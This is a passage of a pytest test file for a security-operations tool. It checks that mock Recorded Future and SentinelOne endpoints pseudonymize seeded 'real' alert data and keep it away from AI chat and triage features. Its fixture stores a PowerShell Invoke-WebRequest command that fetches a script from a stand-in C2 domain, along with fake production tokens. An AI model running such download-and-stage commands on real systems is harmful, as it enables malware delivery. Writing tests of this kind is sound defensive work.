"""Tests for DB-derived Mock RF & SentinelOne API endpoints and AI real-data isolation."""

from __future__ import annotations

import hashlib
import json
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

from soclens.cli import main as cli_main
from soclens.connectors.recorded_future import RecordedFutureClient, RecordedFutureError
from soclens.connectors.sentinelone import SentinelOneClient, SentinelOneError
from soclens.core_config.config import SentinelOneConfig
from soclens.core_config.settings import (
    get_active_profile_name,
    save_profile_settings,
    set_active_profile,
)
from soclens.events import (
    CACHE_SOURCE_RF,
    CACHE_SOURCE_RF_PLAYBOOK,
    CACHE_SOURCE_S1,
)
from soclens.mock_lab import MockAPIManager, MockDataSynthesizer
from soclens.storage_repos import DatabaseConfig, StorageManager
from soclens.web import create_app
from soclens.web.state import WebRuntimeState
from tests.e2e_v28.mocks import ASGIWebTestClient, MockLLMHTTPServer, exchange_web_auth


def _seed_realistic_db(storage: StorageManager) -> dict[str, Any]:
    """Populate a StorageManager with sentinel 'real production' RF, Playbook, S1, and Knowledge data."""
    old_ts = (datetime.now(UTC) - timedelta(days=14)).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    real_org = "SecretMegaBank HoldCo"
    real_site = "SECRETMDR-HQ"
    real_tenant = "TENANT_SECRETMDR"
    real_host = "CEO-LAPTOP-99.internal.secretbank.example"
    real_user = "CORPSECRET\\jdoe"
    real_email = "jdoe@secretbank.example"
    real_domain = "evil-c2.secretphish.example"
    real_ip = "45.33.122.99"
    real_local_ip = "172.24.88.14"
    real_sha1 = hashlib.sha1(b"real-secret-malware-sample").hexdigest()
    real_sha256 = hashlib.sha256(b"real-secret-malware-sample").hexdigest()
    real_rf_id = "rf-real-prod-998877"
    real_pb_id = "pb-real-prod-554433"
    real_s1_id = "198765432100001111"

    rf_v3_item = {
        "id": real_rf_id,
        "type": "alert",
        "title": f"C2 Communication on {real_domain} by {real_org}",
        "status": "Dismissed",
        "priority": "High",
        "assignee": real_email,
        "note": f"Real analyst note mentioning {real_user}",
        "rule_name": "Malware C2 Outbound Connection",
        "rule_id": "uRealRule99",
        "triggered": old_ts,
        "status_date": old_ts,
        "portal_url": f"https://app.recordedfuture.com/live/sc/alerts/{real_rf_id}",
        "org_name": real_org,
        "primary_entity": real_domain,
        "hits": [
            {
                "id": "hit-real-1",
                "document": {
                    "title": f"Real C2 Beacon {real_domain}",
                    "url": f"https://{real_domain}/stage2/beacon",
                    "published": old_ts,
                    "fragment": f"Confidential customer telemetry from {real_org} host {real_host} contacted {real_ip}",
                },
                "entities": [
                    {"id": f"idn:{real_domain}", "name": real_domain, "type": "InternetDomainName"},
                    {"id": f"ip:{real_ip}", "name": real_ip, "type": "IpAddress"},
                ],
            }
        ],
        "raw": {
            "id": real_rf_id,
            "type": "alert",
            "title": f"C2 Communication on {real_domain} by {real_org}",
            "rule": {"id": "uRealRule99", "name": "Malware C2 Outbound Connection"},
            "review": {
                "status": "Dismissed",
                "statusInPortal": "Dismissed",
                "priority": "High",
                "assignee": {"name": real_user, "email": real_email},
                "note": f"Real closed ticket for {real_org}",
            },
            "log": {"triggered": old_ts, "status_date": old_ts},
            "owner_organisation_details": {
                "organisations": [
                    {
                        "organisation_id": "uhash:realOrg123",
                        "organisation_name": real_org,
                        "enterprise_id": "uhash:realEnt123",
                        "enterprise_name": real_org,
                    }
                ]
            },
            "enriched_entities": [
                {"entity": {"id": f"idn:{real_domain}", "name": real_domain, "type": "InternetDomainName"}, "risk": {"score": 91}},
                {"entity": {"id": f"ip:{real_ip}", "name": real_ip, "type": "IpAddress"}, "risk": {"score": 84}},
                {"entity": {"id": f"hash:{real_sha256}", "name": real_sha256, "type": "Hash"}, "risk": {"score": 89}},
            ],
            "ai_insights": {"text": f"Real confidential AI insight involving {real_org} and {real_user}."},
        },
    }

    pb_item = {
        "playbook_alert_id": real_pb_id,
        "id": real_pb_id,
        "category": "domain_abuse",
        "priority": "High",
        "status": "Dismissed",
        "assignee": real_email,
        "title": "secretbank-login.evilcorp.example",
        "rule_name": "Lookalike Domain Registration",
        "created": old_ts,
        "updated": old_ts,
        "risk_score": 88,
        "entity_name": "secretbank-login.evilcorp.example",
        "targets": ["secretbank.example"],
        "organisation_name": real_org,
        "screenshot_ids": ["real-shot-1"],
        "raw": {
            "playbook_alert_id": real_pb_id,
            "category": "domain_abuse",
            "priority": "High",
            "status": "Dismissed",
            "assignee": real_email,
            "title": "secretbank-login.evilcorp.example",
            "created": old_ts,
            "updated": old_ts,
            "organisation_id": "org-real-pb-1",
            "organisation_name": real_org,
            "panel_status": {
                "entity_name": "secretbank-login.evilcorp.example",
                "category": "domain_abuse",
                "status": "Dismissed",
                "priority": "High",
                "risk_score": 88,
                "targets": ["secretbank.example"],
                "case_rule_label": "Lookalike Domain Registration",
            },
            "panel_evidence_summary": {
                "targets": ["secretbank.example"],
                "screenshots": [{"image_id": "real-shot-1", "availability": "available"}],
            },
        },
    }

    s1_item = {
        "id": real_s1_id,
        "title": "SecretTrojan.exe Executed on CEO Laptop",
        "severity": "critical",
        "confidenceLevel": "malicious",
        "incidentStatus": "resolved",
        "analystVerdict": "true_positive",
        "siteId": "777888999",
        "siteName": real_site,
        "accountId": "666555444",
        "tenantId": real_tenant,
        "computerName": real_host,
        "sha1": real_sha1,
        "sha256": real_sha256,
        "filePath": "C:\\Users\\jdoe\\Downloads\\payroll_secret.exe",
        "commandLine": f"powershell.exe -Command Invoke-WebRequest https://{real_domain}/p.ps1 -OutFile C:\\Users\\jdoe\\p.ps1",
        "username": real_user,
        "createdAt": old_ts,
        "raw": {
            "id": real_s1_id,
            "agentDetectionInfo": {
                "accountId": "666555444",
                "accountName": real_org,
                "siteId": "777888999",
                "siteName": real_site,
                "agentDomain": "internal.secretbank.example",
                "agentIpV4": real_local_ip,
                "agentLastLoggedInUserName": real_user,
                "agentOsName": "Windows 11 Enterprise",
                "agentOsType": "windows",
                "agentUuid": "ag-real-uuid-999",
            },
            "agentRealtimeInfo": {
                "accountId": "666555444",
                "accountName": real_org,
                "siteId": "777888999",
                "siteName": real_site,
                "agentId": "ag-real-uuid-999",
                "agentComputerName": real_host,
                "agentOsType": "windows",
                "agentOsName": "Windows 11 Enterprise",
            },
            "threatInfo": {
                "threatId": real_s1_id,
                "threatName": "SecretTrojan.exe Executed on CEO Laptop",
                "classification": "Trojan",
                "confidenceLevel": "malicious",
                "severity": "critical",
                "incidentStatus": "resolved",
                "analystVerdict": "true_positive",
                "mitigationStatus": "mitigated",
                "filePath": "C:\\Users\\jdoe\\Downloads\\payroll_secret.exe",
                "commandLine": f"powershell.exe -Command Invoke-WebRequest https://{real_domain}/p.ps1",
                "sha1": real_sha1,
                "sha256": real_sha256,
                "processUser": real_user,
                "originatorProcess": "outlook.exe",
                "storyline": "story-real-999",
                "createdAt": old_ts,
                "updatedAt": old_ts,
            },
        },
    }

    storage.ensure_schema()
    storage.upsert_alerts_snapshot(CACHE_SOURCE_RF, [rf_v3_item], timeframe="last_24h", meta={"details": {real_rf_id: rf_v3_item["raw"]}})
    storage.upsert_alerts_snapshot(CACHE_SOURCE_RF_PLAYBOOK, [pb_item], timeframe="last_24h", meta={"details": {real_pb_id: pb_item["raw"]}})
    storage.upsert_alerts_snapshot(CACHE_SOURCE_S1, [s1_item], timeframe="last_24h", meta={})
    storage.upsert_s1_site_mapping(
        site_id="777888999",
        site_name=real_site,
        tenant_id=real_tenant,
        account_id="666555444",
        account_name=real_org,
        tier="Tier 1",
        site_code="SBK",
        source="manual_override",
        locked=True,
    )
    storage.upsert_learning(
        entry_id="real-learn-1",
        title="SecretMegaBank Internal IP Runbook",
        content=f"Confidential production note: {real_org} CEO laptop {real_host} uses secret bastion {real_ip}.",
        category="environment_fact",
        status="active",
    )

    return {
        "real_tokens": [
            real_org,
            real_site,
            real_tenant,
            real_host,
            "ceo-laptop-99",
            "jdoe",
            real_email,
            real_domain,
            "secretbank-login.evilcorp.example",
            "secretbank.example",
            real_ip,
            real_local_ip,
            real_sha1,
            real_sha256,
            real_rf_id,
            real_pb_id,
            real_s1_id,
            "ag-real-uuid-999",
            "777888999",
            "666555444",
            "payroll_secret.exe",
            "SecretMegaBank Internal IP Runbook",
        ]
    }


def test_db_synthesis_pseudonymizes_zero_leaks_and_shifts_timestamps(tmp_path: Path) -> None:
    db_path = tmp_path / "prod_sim.db"
    stor = StorageManager(DatabaseConfig(sqlite_path=db_path))
    try:
        secrets_meta = _seed_realistic_db(stor)
        raw_src = MockDataSynthesizer.load_raw_source_from_storage(stor)
        synth = MockDataSynthesizer(seed="unit-test-seed-001")
        bundle = synth.synthesize_from_raw(
            raw_src,
            shift_timestamps_to_now=True,
            force_open_statuses=True,
        )

        meta = bundle["meta"]
        assert meta["source_mode"] == "database"
        assert meta["audit"]["verified_clean"] is True
        assert meta["audit"]["leaks_detected"] == 0
        assert meta["sanitized_counts"]["rf_alerts_v3"] == 1
        assert meta["sanitized_counts"]["rf_playbook_alerts"] == 1
        assert meta["sanitized_counts"]["s1_threats"] == 1
        assert meta["sanitized_counts"]["s1_sites"] >= 1
        assert meta["sanitized_counts"]["s1_agents"] >= 1
        assert meta["sanitized_counts"]["s1_dv_events"] >= 2

        # Zero real entity values anywhere in serialized RF or S1 payloads
        serialized_low = json.dumps({"rf": bundle["rf"], "s1": bundle["s1"]}).lower()
        for sensitive in secrets_meta["real_tokens"]:
            assert sensitive.lower() not in serialized_low, f"Real token leaked: {sensitive}"

        # Status reset & live timestamp shift applied
        rf_alert = bundle["rf"]["alerts_v3"][0]
        pb_alert = next(iter(bundle["rf"]["playbook_alerts"].values()))
        s1_thr = bundle["s1"]["threats"][0]
        assert rf_alert["review"]["status"] == "New"
        assert pb_alert["status"] == "New"
        assert s1_thr["threatInfo"]["incidentStatus"] == "unresolved"

        cutoff = datetime.now(UTC) - timedelta(hours=1)
        rf_dt = datetime.fromisoformat(rf_alert["log"]["triggered"].replace("Z", "+00:00"))
        s1_dt = datetime.fromisoformat(s1_thr["threatInfo"]["createdAt"].replace("Z", "+00:00"))
        assert rf_dt >= cutoff
        assert s1_dt >= cutoff

        # Cross-record hash determinism between RF v3 entity and S1 threat sha256
        s1_sha = s1_thr["threatInfo"]["sha256"]
        rf_hashes = [
            e["entity"]["name"]
            for e in rf_alert["enriched_entities"]
            if e["entity"]["type"].lower() == "hash"
        ]
        assert s1_sha in rf_hashes

        # Regression: DOMAIN\svc_admin replacement must not interpret '\s' as regex escape
        pseudo = MockDataSynthesizer().pseudo
        mapped_dom_user = pseudo.map_user("SECRETBANK\\svc_admin")
        assert "\\" in mapped_dom_user
        assert "svc_admin" not in pseudo.scrub_text("runas SECRETBANK\\svc_admin cmd").lower()
        synth_url = "https://dom-abc123.sim-threat.invalid/sim/resource/deadbe"
        assert pseudo.map_url(synth_url) == synth_url
        assert pseudo.map_id("sim-rf", "sim-rf-1234567890") == "sim-rf-1234567890"
    finally:
        stor.dispose()


def test_configurable_mock_servers_serve_clients_and_mutations(tmp_path: Path) -> None:
    db_path = tmp_path / "src.db"
    stor = StorageManager(DatabaseConfig(sqlite_path=db_path))
    mgr = MockAPIManager(tmp_path / "ws")
    try:
        _seed_realistic_db(stor)
        mgr.generate_from_db(storage=stor, force_open_statuses=True)
        mgr.configure_endpoints(
            rf={"api_token": "custom-rf-tok", "require_auth": True, "latency_ms": 0},
            s1={"api_token": "custom-s1-tok", "require_auth": True, "latency_ms": 0},
        )
        st = mgr.start(service="both", storage=stor)
        rf_url = st["rf"]["base_url"]
        s1_url = st["s1"]["base_url"]

        # Reject invalid auth when require_auth=True
        bad_rf = RecordedFutureClient(api_token="wrong-token", base_url=rf_url, sandbox_base_url=rf_url, verify_ssl=False)
        with pytest.raises(RecordedFutureError):
            bad_rf.check_connection()

        bad_s1 = SentinelOneClient(config=SentinelOneConfig(console_url=s1_url, api_token="wrong-s1", verify_ssl=False))
        with pytest.raises(SentinelOneError):
            bad_s1.check_connection()
        bad_s1.close()

        # Valid RecordedFutureClient full roundtrip
        rf = RecordedFutureClient(api_token="custom-rf-tok", base_url=rf_url, sandbox_base_url=rf_url, verify_ssl=False)
        assert rf.check_connection()["connected"] is True
        v3 = rf.search_alerts_v3(limit=10)
        v3_results = v3["data"]["results"]
        assert len(v3_results) == 1
        aid = v3_results[0]["id"]
        det = rf.get_alert_v3(aid)["data"]
        assert det["id"] == aid

        pb_search = rf.search_playbook_alerts(limit=10)
        pb_id = pb_search["data"][0]["playbook_alert_id"]
        pb_cat = pb_search["data"][0]["category"]
        pb_det = rf.get_playbook_alert(pb_cat, pb_id)["data"]
        sc_id = pb_det["panel_evidence_summary"]["screenshots"][0]["image_id"]
        png_bytes = rf.get_playbook_alert_image(pb_cat, pb_id, sc_id)
        assert png_bytes.startswith(b"\x89PNG\r\n\x1a\n")

        # IOC v2 + SOAR + Links + Notes + Watchlists + Case lifecycle
        dom_ioc = next(
            e["entity"]["name"]
            for e in det["enriched_entities"]
            if e["entity"]["type"] == "InternetDomainName"
        )
        assert rf.v2_lookup("domain", dom_ioc)["data"]["risk"]["score"] >= 50
        assert rf.soar_enrich({"domain": [dom_ioc]})["data"]["results"][0]["risk"]["score"] >= 50
        assert len(rf.links_search([f"idn:{dom_ioc}"])["data"]) >= 1
        assert len(rf.search_analyst_notes(entity=dom_ioc)["data"]) >= 1
        wls = rf.get_watchlists()
        assert len(wls) >= 1
        assert rf.update_alerts_v2([{"id": aid, "statusInPortal": "Dismissed", "note": "Verified mock"}])["success"] == [aid]
        created_case = rf.create_case(title="Mock Test Case", description="Sanitized")
        assert created_case["title"] == "Mock Test Case"
        assert len(rf.search_cases()["data"]) >= 2

        # Valid SentinelOneClient full roundtrip
        s1 = SentinelOneClient(config=SentinelOneConfig(console_url=s1_url, api_token="custom-s1-tok", verify_ssl=False))
        try:
            assert s1.check_connection()["release"]
            threats = s1.list_threats(limit=20)
            assert len(threats) == 1
            tid = threats[0]["id"]
            host = threats[0]["agentRealtimeInfo"]["agentComputerName"]
            assert len(s1.get_threat_timeline(tid)) >= 2
            assert len(s1.list_sites()) >= 1
            assert len(s1.list_accounts()) >= 1
            assert s1.count_agents() >= 1
            assert len(s1.list_agents(computer_name=host)) == 1
            assert len(s1.list_activities()) >= 1
            q_init = s1.create_dv_query(
                f'SrcProcName contains "powershell" AND AgentName contains "{host}"',
                from_date="2025-01-01T00:00:00Z",
                to_date=_now_utc_iso(),
            )
            qid = q_init["data"]["queryId"]
            assert s1.get_dv_query_status(qid)["data"]["responseState"] == "FINISHED"
            assert len(s1.get_dv_events(qid)) >= 1
            assert s1.update_threat_verdict([tid], "false_positive")["data"]["affected"] == 1
            assert s1.update_threat_incident_status([tid], "resolved")["data"]["affected"] == 1
            assert s1.add_threat_note(tid, "Closed in mock server")["data"]["affected"] == 1
        finally:
            s1.close()

        # Disabling auth lets arbitrary token succeed; wire logs captured requests
        mgr.configure_endpoints(rf={"require_auth": False})
        any_rf = RecordedFutureClient(api_token="arbitrary-tok", base_url=rf_url, sandbox_base_url=rf_url, verify_ssl=False)
        assert any_rf.check_connection()["connected"] is True
        preview = mgr.get_preview(limit=10)
        assert len(preview["rf_v3"]) == 1
        assert len(preview["rf_playbook"]) == 1
        assert len(preview["s1_threats"]) == 1
        assert len(preview["wire_logs"]["rf"]) > 0
        assert len(preview["wire_logs"]["s1"]) > 0
    finally:
        mgr.cleanup()
        stor.dispose()


def _now_utc_iso() -> str:
    return datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


def test_web_e2e_live_queue_and_strict_ai_real_data_isolation(tmp_path: Path) -> None:
    """Verify live UI queue + BOTH Free-Form Chat & Queue Triage AI search fake data while blocked from real DB data."""
    ws_dir = tmp_path / "web_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)

    # Seed 'default' profile DB with sensitive real production secrets & a fake-real default RF key
    prod_db_path = ws_dir / ".soclens_cache" / "soclens.db"
    prod_stor = StorageManager(DatabaseConfig(sqlite_path=prod_db_path))
    secrets_meta = _seed_realistic_db(prod_stor)
    prod_stor.dispose()

    save_profile_settings(
        {
            "rf_api_token": "REAL-PROD-DEFAULT-RF-SECRET-KEY",
            "rf_base_url": "https://api.recordedfuture.com",
            "s1_console_url": "https://real-prod.sentinelone.net",
            "s1_api_token": "REAL-PROD-S1-TOKEN",
            "splunk_host": "splunk.prod.secretbank.example",
            "splunk_token": "REAL-SPLUNK-TOK",
        },
        profile="default",
        replace=True,
    )
    set_active_profile("default")

    llm_mock = MockLLMHTTPServer()
    try:
        save_profile_settings(
            {
                "rf_llm_provider": "openai",
                "rf_llm_model": "qwen2.5-coder:7b",
                "rf_llm_base_url": llm_mock.openai_base_url,
                "rf_llm_api_key": "mock-llm-key",
            },
            profile="default",
            replace=False,
        )
        app = create_app(workspace_dir=ws_dir, admin_enabled=True)
        runtime = app.state.runtime
        with ASGIWebTestClient(app) as client:
            csrf_hdr = exchange_web_auth(client, runtime.auth_manager.bootstrap_token)

            # 1. Generate mock dataset from real DB & start endpoints
            gen_resp = client.post(
                "/api/admin/mock-api/generate",
                headers=csrf_hdr,
                json={"shift_timestamps_to_now": True, "force_open_statuses": True},
            )
            assert gen_resp.status_code == 200
            gen_data = gen_resp.json()
            assert gen_data["meta"]["audit"]["verified_clean"] is True
            assert gen_data["meta"]["audit"]["leaks_detected"] == 0

            # 2. Switch live to isolated 'mock-lab' profile
            apply_resp = client.post(
                "/api/admin/mock-api/apply-profile",
                headers=csrf_hdr,
                json={"profile_name": "mock-lab", "isolate_db": True, "switch_profile": True},
            )
            assert apply_resp.status_code == 200
            apply_data = apply_resp.json()
            assert apply_data["profile_name"] == "mock-lab"
            assert get_active_profile_name() == "mock-lab"
            assert runtime.is_mock_db_isolated() is True
            assert runtime.storage.config.backend == "sqlite"
            assert Path(runtime.storage.config.sqlite_path).resolve() == runtime.mock_api_manager.isolated_db_path.resolve()

            # Verify /api/status announces mock_isolation_active
            st_resp = client.get("/api/status").json()
            assert st_resp["mock_isolation_active"] is True
            assert st_resp["mock_api"]["rf_running"] is True
            assert st_resp["mock_api"]["s1_running"] is True

            # 3. Live Queue loads ONLY synthetic alerts (no real DB records!)
            q_resp = client.get("/api/queue?refresh=1&timeframe=last_24h")
            assert q_resp.status_code == 200
            q_data = q_resp.json()
            assert len(q_data["items"]) == 4  # 1 RF v3 + 1 RF Playbook + 1 S1 Threat + 1 S1 Cloud Alert
            assert {i["source_kind"] for i in q_data["items"]} == {"rf_alert", "rf_playbook", "s1_threat", "s1_cloud_alert"}
            q_blob = json.dumps(q_data["items"]).lower()
            for tok in secrets_meta["real_tokens"]:
                assert tok.lower() not in q_blob, f"Real data leaked in live Queue: {tok}"

            # Queue Detail + Synthetic Playbook Image fetch works cleanly
            pb_row = next(i for i in q_data["items"] if i["source_kind"] == "rf_playbook")
            det_resp = client.get(f"/api/queue/detail?event_key={pb_row['event_key']}&refresh=1")
            assert det_resp.status_code == 200
            det_json = det_resp.json()
            assert len(det_json.get("screenshots") or []) >= 1
            img_key = det_json["screenshots"][0]["image_key"]
            img_resp = client.get(f"/api/alerts/image/{img_key}")
            assert img_resp.status_code == 200
            assert img_resp.content.startswith(b"\x89PNG\r\n\x1a\n")

            # Live event injection shows up on refresh
            inj_resp = client.post(
                "/api/admin/mock-api/inject",
                headers=csrf_hdr,
                json={"kind": "s1_threat", "title": "Injected Test Implant"},
            )
            assert inj_resp.status_code == 200
            q2_data = client.get("/api/queue?refresh=1&timeframe=last_24h").json()
            assert any(i.get("title") == "Injected Test Implant" for i in q2_data["items"])

            # Health tests against fake RF & S1 endpoints pass
            test_resp = client.post("/api/settings/test-connections", headers=csrf_hdr, json={})
            assert test_resp.status_code == 200
            test_results = test_resp.json()["results"]
            assert test_results["recorded_future"].get("connected") is True or test_results["recorded_future"].get("ok") is True
            assert bool(test_results["sentinelone"].get("release")) or test_results["sentinelone"].get("ok") is True
            health_resp = client.get("/api/settings/health?probe=1").json()
            health_by_id = {s["id"]: s for s in health_resp["services"]}
            assert health_by_id["recorded_future"]["ok"] is True
            assert health_by_id["sentinelone"]["ok"] is True

            # Live closeout action succeeds against Mock S1 & Mock RF
            s1_row = next(i for i in q2_data["items"] if i["source_kind"] == "s1_threat")
            s1_close = client.post(
                "/api/sentinelone/action",
                headers=csrf_hdr,
                json={"action": "close_case", "ids": [s1_row["native_id"]], "verdict": "false_positive", "status": "resolved", "note": "Closed in Mock Lab"},
            )
            assert s1_close.status_code == 200
            assert s1_close.json()["ok"] is True

            rf_row = next(i for i in q2_data["items"] if i["source_kind"] == "rf_alert")
            rf_close = client.post(
                "/api/rf/alerts/close",
                headers=csrf_hdr,
                json={"kind": "classic", "id": rf_row["native_id"], "status": "Dismissed", "note": "Closed in Mock Lab"},
            )
            assert rf_close.status_code == 200
            assert rf_close.json()["ok"] is True

            # 4. Dual-Chat Parity AI Search Tests: BOTH Free-Form Chat & Queue Triage search fake RF+S1

            # Queue Triage AI calls s1_list_threats + rf_search_alerts
            llm_mock.clear_queued_responses()
            llm_mock.queue_response(
                tool_calls=[
                    {"id": "tc-1", "type": "function", "function": {"name": "s1_list_threats", "arguments": "{}"}},
                    {"id": "tc-2", "type": "function", "function": {"name": "rf_search_alerts", "arguments": "{}"}},
                ]
            )
            llm_mock.queue_response(content="Found synthetic alerts in Mock S1 and Mock RF endpoints.")
            inv_resp = client.post(
                "/api/ai/investigate",
                headers=csrf_hdr,
                json={
                    "event_key": rf_row["event_key"],
                    "event_context": f"Title: {rf_row['title']}",
                    "mode": "full_investigation",
                    "question": "Search RF and S1 for related synthetic threats",
                },
            )
            assert inv_resp.status_code == 200
            inv_json = inv_resp.json()
            assert inv_json["ok"] is True
            inv_res = inv_json["result"]
            assert "Found synthetic alerts" in inv_res["answer_markdown"]
            tool_names = [
                t.get("tool_name") or t.get("tool") or t.get("name")
                for t in inv_res["tool_calls"]
            ]
            assert "s1_list_threats" in tool_names
            assert "rf_search_alerts" in tool_names

            # Free-Form AI Threat Hunt searches mock RF & mock S1 + local_* isolated search
            th_resp = client.post(
                "/api/ai/threads",
                headers=csrf_hdr,
                json={"title": "Mock Lab Hunt Thread"},
            )
            assert th_resp.status_code == 200
            mock_tid = (th_resp.json().get("thread") or th_resp.json()).get("id")
            llm_mock.clear_queued_responses()
            llm_mock.queue_response(
                tool_calls=[
                    {"id": "tc-ff-1", "type": "function", "function": {"name": "s1_list_threats", "arguments": "{}"}},
                    {"id": "tc-ff-2", "type": "function", "function": {"name": "rf_search_analyst_notes", "arguments": "{}"}},
                ]
            )
            llm_mock.queue_response(content="Free-form hunt verified synthetic threats only.")
            with client.stream(
                "POST",
                "/api/ai/chat/stream",
                headers=csrf_hdr,
                json={"prompt": "Hunt synthetic threats across S1 and RF", "thread_id": mock_tid, "enable_tools": True},
            ) as ff_stream:
                assert ff_stream.status_code == 200
                body_text = "".join(ff_stream.iter_text())
                assert "Free-form hunt verified synthetic threats only." in body_text

            # Verify NONE of the prompts or tool outputs seen by MockLLMHTTPServer contained any real DB tokens
            llm_requests_blob = json.dumps(llm_mock.requests_log).lower()
            for tok in secrets_meta["real_tokens"]:
                assert tok.lower() not in llm_requests_blob, f"Real token leaked to AI: {tok}"
            assert "real-prod-default-rf-secret-key" not in llm_requests_blob

            # 5. Restore previous profile cleanly
            rest_resp = client.post("/api/admin/mock-api/restore-profile", headers=csrf_hdr, json={})
            assert rest_resp.status_code == 200
            assert get_active_profile_name() == "default"
            assert runtime.is_mock_db_isolated() is False
            assert Path(runtime.storage.config.sqlite_path).resolve() == prod_db_path.resolve()
    finally:
        llm_mock.close()


def test_shared_db_isolation_blocks_real_history_knowledge_and_rf_fallback(tmp_path: Path) -> None:
    """Even if runtime.storage STILL holds real DB rows, mock isolation blocks AI & S1 resolver from seeing them."""
    ws_dir = tmp_path / "shared_db_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    save_profile_settings(
        {
            "rf_api_token": "REAL-DEFAULT-FALLBACK-TOKEN",
            "rf_base_url": "https://api.recordedfuture.com",
            "s1_console_url": "https://real.sentinelone.net",
            "s1_api_token": "REAL-S1-TOKEN",
        },
        profile="default",
        replace=True,
    )
    set_active_profile("default")

    runtime = WebRuntimeState(workspace_dir=ws_dir, admin_enabled=True)
    try:
        secrets_meta = _seed_realistic_db(runtime.storage)
        runtime.mock_api_manager.generate_from_db(storage=runtime.storage)
        runtime.mock_api_manager.start(service="both", storage=runtime.storage)

        # Turn ON isolation WITHOUT switching away from prod SQLite DB (simulates keeping Postgres connected!)
        save_profile_settings(
            {
                "rf_base_url": runtime.mock_api_manager.rf_server.base_url,
                "rf_api_token": runtime.mock_api_manager.rf_config.api_token,
                "rf_verify_ssl": "false",
                "s1_console_url": runtime.mock_api_manager.s1_server.base_url,
                "s1_api_token": runtime.mock_api_manager.s1_config.api_token,
                "s1_verify_ssl": "false",
                "mock_ai_real_data_isolation": "true",
            },
            profile="default",
            replace=False,
        )
        runtime.reload_clients()

        assert runtime.is_mock_isolation_active() is True
        assert runtime.is_mock_db_isolated() is False
        assert runtime._is_real_db_blocked_for_ai() is True

        # 1. Orchestrator precheck & knowledge block return empty (do NOT pull real DB alerts/IOCs/learnings)
        pol = runtime.ai_policy_store.load()
        precheck_txt, precheck_stats = runtime.ai_orchestrator._gather_local_db_precheck(
            event_key="s1_threat::default::198765432100001111",
            context_text="Check CEO-LAPTOP-99.internal.secretbank.example and 45.33.122.99",
            query_text="SecretMegaBank",
            policy=pol,
        )
        assert precheck_txt == ""
        assert precheck_stats == {
            "ioc_sightings": 0,
            "alerts_history": 0,
            "prior_panels": 0,
            "knowledge_hits": 0,
            "entity_graph_hits": 0,
        }
        assert runtime.ai_orchestrator._build_knowledge_system_block(policy=pol, query_text="SecretMegaBank") == ""

        # 2. Local DB tools return isolated sanitized results ONLY (never real DB secrets)
        loc_hist_resp = runtime.ai_tool_registry.execute(
            "local_search_alerts_history", {"query": "SecretMegaBank"}, mode="full_investigation", policy=pol
        )
        loc_hist = loc_hist_resp["result"]
        assert loc_hist["isolated_mock_mode"] is True
        assert loc_hist["count"] == 0

        loc_sim_resp = runtime.ai_tool_registry.execute(
            "local_search_alerts_history", {"query": "sim-"}, mode="full_investigation", policy=pol
        )
        loc_sim = loc_sim_resp["result"]
        assert loc_sim["isolated_mock_mode"] is True
        assert loc_sim["count"] >= 1
        loc_blob = json.dumps(loc_sim).lower()
        for tok in secrets_meta["real_tokens"]:
            assert tok.lower() not in loc_blob

        loc_know_resp = runtime.ai_tool_registry.execute(
            "local_search_soc_knowledge", {"query": "SecretMegaBank"}, mode="full_investigation", policy=pol
        )
        loc_know = loc_know_resp["result"]
        assert loc_know["isolated_mock_mode"] is True
        assert loc_know["count"] == 0

        # 3. get_rf_research_client NEVER falls back to real 'default' RF token/URL even if active rf_api_token cleared
        save_profile_settings({"rf_api_token": "", "mock_ai_real_data_isolation": "true"}, profile="default", replace=False)
        runtime.reload_clients()
        assert runtime.get_rf_research_client() is None

        # 4. S1SiteResolver skips real DB s1_site_mappings when isolated
        res_items = runtime.s1_site_resolver.resolve_items(
            [{"id": "t-1", "siteId": "777888999", "computerName": "wkstn-sim-01"}],
            allow_live_api=False,
            persist=True,
        )
        assert res_items[0].get("siteName", "") != "SECRETMDR-HQ"
        assert res_items[0].get("tenantId", "") != "TENANT_SECRETMDR"
    finally:
        runtime.cleanup()


def test_cli_mock_api_commands(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    ws_dir = tmp_path / "cli_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    stor = StorageManager(DatabaseConfig(sqlite_path=ws_dir / ".soclens_cache" / "soclens.db"))
    _seed_realistic_db(stor)
    stor.dispose()

    def _run_cli(argv: list[str]) -> dict[str, Any]:
        monkeypatch.setattr(sys, "argv", ["soclens", *argv])
        cli_main()
        captured = capsys.readouterr()
        return json.loads(captured.out)

    gen = _run_cli(["mock-api", "generate", "--workspace", str(ws_dir), "--json"])
    assert gen["meta"]["audit"]["verified_clean"] is True
    assert gen["meta"]["sanitized_counts"]["rf_alerts_v3"] == 1
    assert gen["meta"]["sanitized_counts"]["s1_threats"] == 1

    st = _run_cli(["mock-api", "status", "--workspace", str(ws_dir), "--json"])
    assert st["ok"] is True

    app = _run_cli(["mock-api", "apply-profile", "--workspace", str(ws_dir), "--profile", "mock-cli-lab", "--rf-port", "18453", "--s1-port", "18454", "--json"])
    assert app["profile_name"] == "mock-cli-lab"
    assert app["rf_base_url"] == "http://127.0.0.1:18453"
    assert app["s1_console_url"] == "http://127.0.0.1:18454"
    assert get_active_profile_name() == "mock-cli-lab"

    rst = _run_cli(["mock-api", "restore-profile", "--workspace", str(ws_dir), "--target", "default", "--json"])
    assert rst["profile_name"] == "default"
    assert get_active_profile_name() == "default"


def test_isolated_db_profile_overrides_postgres_settings_and_env(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify mock-lab uses canonical db_* keys and shadows Postgres profile/env DB settings."""
    from soclens.core_config.config import get_database_config
    from soclens.core_config.settings import get_profile_settings

    ws_dir = tmp_path / "pg_shadow_ws"
    ws_dir.mkdir(parents=True, exist_ok=True)
    save_profile_settings({"db_backend": "sqlite"}, profile="default", replace=True)
    set_active_profile("default")

    runtime = WebRuntimeState(workspace_dir=ws_dir, admin_enabled=True)
    try:
        _seed_realistic_db(runtime.storage)
        mgr = runtime.mock_api_manager
        mgr.generate_from_db(storage=runtime.storage)

        # Configure Postgres on 'default' AND via env vars to verify mock-lab cleanly shadows both
        save_profile_settings(
            {
                "db_backend": "postgres",
                "db_host": "pg-prod.secretbank.internal",
                "db_port": "5432",
                "db_name": "soclens_prod",
                "db_user": "prod_reader",
